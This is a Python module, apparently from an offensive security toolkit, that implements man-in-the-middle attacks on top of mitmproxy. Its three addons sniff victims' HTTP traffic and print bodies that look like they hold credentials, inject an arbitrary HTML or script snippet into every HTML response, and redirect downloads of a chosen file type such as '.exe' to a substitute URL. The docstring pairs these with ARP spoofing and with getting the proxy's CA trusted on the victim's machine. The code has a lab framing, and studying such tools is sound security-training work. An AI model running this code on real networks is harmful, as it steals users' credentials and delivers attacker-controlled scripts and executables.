"""Cross-platform HTTP(S) man-in-the-middle tools, built on mitmproxy.

This replaces the old Linux-only NetfilterQueue tools (HTTP sniffer, code
injector, file interceptor). mitmproxy is pure Python and runs on Windows,
macOS and Linux, so these work on any OS — no iptables, no kernel packet queue.

The model shifts from "poison the kernel's packet queue" to "the victim's
traffic flows through Nethra's proxy":

  * In a lab, point the victim's proxy settings (or browser) at this host:port.
  * For transparent redirection, combine with the ARP spoofer and a port
    redirect so the victim's :80/:443 lands on the proxy.
  * For HTTPS, install/trust the mitmproxy CA on the victim (``~/.mitmproxy``);
    without it, only clear-text HTTP is readable — which is itself the lesson.

The packet-rewriting logic lives in small pure functions so it can be unit
tested with mitmproxy's fake flows, without opening a socket.
"""

from __future__ import annotations

import asyncio
from dataclasses import dataclass, field

from mitmproxy import http
from mitmproxy.options import Options
from mitmproxy.tools.dump import DumpMaster

from ..console import console

_CRED_KEYWORDS = (
    "username", "uname", "user", "login", "email",
    "password", "pass", "passwd", "pwd",
)


# ---- pure transforms (unit-testable, no socket) --------------------------
def find_credentials(body: str) -> str | None:
    """Return the body if it looks like it carries credentials, else None."""
    if body and any(k in body.lower() for k in _CRED_KEYWORDS):
        return body
    return None


def inject_into_html(html: str, snippet: str) -> str:
    """Insert *snippet* just before </body> (or append if there is none)."""
    if "</body>" in html:
        return html.replace("</body>", snippet + "</body>", 1)
    return html + snippet


def path_has_extension(path: str, ext: str) -> bool:
    """True if the URL path (query stripped) ends with *ext* (e.g. '.exe')."""
    ext = ext if ext.startswith(".") else "." + ext
    return path.split("?", 1)[0].lower().endswith(ext.lower())


# ---- addons --------------------------------------------------------------
@dataclass
class Sniffer:
    """Log HTTP requests and flag clear-text credential-looking bodies."""
    urls: int = 0
    creds: int = 0
    captured: list[str] = field(default_factory=list)

    def request(self, flow: http.HTTPFlow) -> None:
        url = flow.request.pretty_url
        self.urls += 1
        self.captured.append(url)
        console.print(f"[accent][+] {flow.request.method}[/accent] [info]{url}[/info]")
        body = flow.request.get_text(strict=False) or ""
        if find_credentials(body):
            self.creds += 1
            console.print(f"[err][!] Possible credentials in body:[/err] {body[:200]}")


@dataclass
class Injector:
    """Inject HTML (e.g. a <script>) into every HTML response."""
    snippet: str
    hits: int = 0

    def response(self, flow: http.HTTPFlow) -> None:
        ctype = flow.response.headers.get("content-type", "")
        if "text/html" not in ctype:
            return
        html = flow.response.get_text(strict=False) or ""
        new = inject_into_html(html, self.snippet)
        if new != html:
            flow.response.set_text(new)  # mitmproxy fixes Content-Length for us
            self.hits += 1
            console.print(f"[err][+] Injected into[/err] [info]{flow.request.pretty_host}[/info]")


@dataclass
class FileReplacer:
    """Replace downloads of a file type with a redirect to another URL."""
    ext: str
    replace_url: str
    hits: int = 0

    def request(self, flow: http.HTTPFlow) -> None:
        if path_has_extension(flow.request.path, self.ext):
            self.hits += 1
            console.print(f"[err][+] {self.ext} download -> {self.replace_url}[/err]")
            # Short-circuit: answer before the real server is ever contacted.
            flow.response = http.Response.make(
                302, b"", {"Location": self.replace_url}
            )


# ---- runner --------------------------------------------------------------
def serve(addons: list, host: str = "0.0.0.0", port: int = 8080) -> None:
    """Run mitmproxy with *addons* until Ctrl+C."""
    async def _run() -> None:
        opts = Options(listen_host=host, listen_port=port)
        master = DumpMaster(opts, with_termlog=False, with_dumper=False)
        master.addons.add(*addons)
        console.print(
            f"[info]Proxy listening on [bold]{host}:{port}[/bold] — point the victim here. "
            f"Ctrl+C to stop.[/info]\n[muted]HTTPS needs the mitmproxy CA trusted on the "
            f"victim (~/.mitmproxy).[/muted]"
        )
        await master.run()

    try:
        asyncio.run(_run())
    except KeyboardInterrupt:
        console.print("\n[ok]Proxy stopped.[/ok]")


def run_sniffer(host: str = "0.0.0.0", port: int = 8080) -> None:
    serve([Sniffer()], host, port)


def run_injector(snippet: str, host: str = "0.0.0.0", port: int = 8080) -> None:
    serve([Injector(snippet)], host, port)


def run_interceptor(ext: str, replace_url: str, host: str = "0.0.0.0", port: int = 8080) -> None:
    serve([FileReplacer(ext, replace_url)], host, port)
